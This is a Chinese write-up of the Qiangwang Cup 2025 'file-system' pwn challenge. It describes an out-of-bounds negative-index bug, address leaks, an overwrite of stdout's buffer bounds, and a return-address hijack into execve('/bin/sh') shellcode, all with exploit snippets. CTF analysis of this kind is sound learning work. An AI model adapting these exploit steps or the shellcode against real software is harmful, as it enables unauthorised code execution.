---
赛事: 强网杯（第九届）
年份: 2025
阶段: 初赛
题目: file-system
方向: Pwn
来源: https://a1b2rt.cn/archives/qwb-s9-file-system
抓取时间: 2026-12-13
完整度: 完整
---

# file-system / Pwn

## 题面
> New glibc, New IO, New Challenge.
> This is a very basic file system, but it's also too basic...

## 分析

### 1. 结构体
```c
struct file_note {
    char name[48];                  // +0
    char file_content[160];         // +0x30
    unsigned __int16 file_content_length;  // +0xd0
    unsigned __int16 file_fd;              // +0xd2
};
```
全局 `file_list[]` 存这些结构体的指针。

### 2. 漏洞：负数下标
`show` / `edit` / `open` 的索引没有做下界检查，**传负数就能向前越界**（`file_list[-11]` 之类）。

### 3. 第一步：造出一个可控的 `file_content_length`
向前读需要 `file_content_length` 不为 0，否则 `show` 什么都不输出。技巧：
1. 先 `open('flag')` 打开大量文件（`for i in range(0x18)`），让 `file_list` 上堆满真实指针 —— 这些指针的值落在合法地址范围，可以被当作「伪造的 length」；
2. 借用 ELF 里的 `__dso_handle`（它指向自身）伪造出一个可控的 `file_content_length`。

### 4. 第二步：`show(-11)` 泄 pie / stack
```python
pie   = uu64(rc(6)) - (0x643782441008 - 0x64378243c000)
hb    = uu64(rc(6)) - 0x84c0
stack = uu64(rc(6)) - 0xaf
```
即 `show(-11)` 会打印 bss 附近的数据，其中含 PIE 指针、heap 指针、stack 指针，分别减固定偏移就得到基址。

### 5. 第三步：改 `_IO_2_1_stdout_` 的缓冲区
`puts` 输出时会往 stdout 缓冲区写；如果把缓冲区末尾的 `\n` 位置改掉，就能「扩大」可读写范围：
```python
edit(-8, p64(hb) + p64(pie + 0x5010) + p64(pie + 0x5018))
```
（`hb` 是 heap 基址，`pie + 0x5010/0x5018` 是 `_IO_buf_base/_IO_buf_end` 的落点）

### 6. 第四步：改返回地址到 RWX 区
程序自己 mmap 了一块 `rwx` 区，地址固定 `0x20250000`：
```python
shellcode_addr = 0x20250000
shellcode = b'H\xbb/bin/sh\x00ST_1\xf6j;X\x99\x0f\x05\x00\x00\x00'
#   mov rbx, "/bin/sh"   ; push rbx ; ... ; push 0x3b ; pop rax ; cdq ; syscall
edit(-11, p64(stack - 0x30 - 0x28))        # 改 edit 的返回地址 -> shellcode 区
edit(-5, shellcode + p64(shellcode_addr) + p64(0) + p64(shellcode_addr))
```

### 7. shellcode 说明
```
48 bb 2f 62 69 6e 2f 73 68 00    mov rbx, 0x0068732f6e69622f   ; "/bin/sh"
53                               push rbx
54                               push rsp
5f                               pop rdi
6a 3b                            push 0x3b
58                               pop rax                        ; __NR_execve = 59
99                               cdq                            ; rdx = 0
0f 05                            syscall
```

## 脚本
`exp.py`（完整，含 helper `getProcess/sla/rc/uu64/ita`）。

## flag
公开题解未给出 flag 明文（附件里 `fake-flag` 是占位）。

## 备注
- 题目强调「New glibc, New IO」：标准 `_IO_FILE` 利用链在新 glibc（2.35+）里已经改废了，所以这题走的是**改 stdout 缓冲边界扩大原语**的思路，不走 FSOP。
- 作者 a1b2rt 的另一条思路：负数下标本身可以向前改 `file_list` 前的内容，包括 `_IO_2_1_stdout_`（因为它在 libc 的 data 段、而 `file_list` 在 bss）。
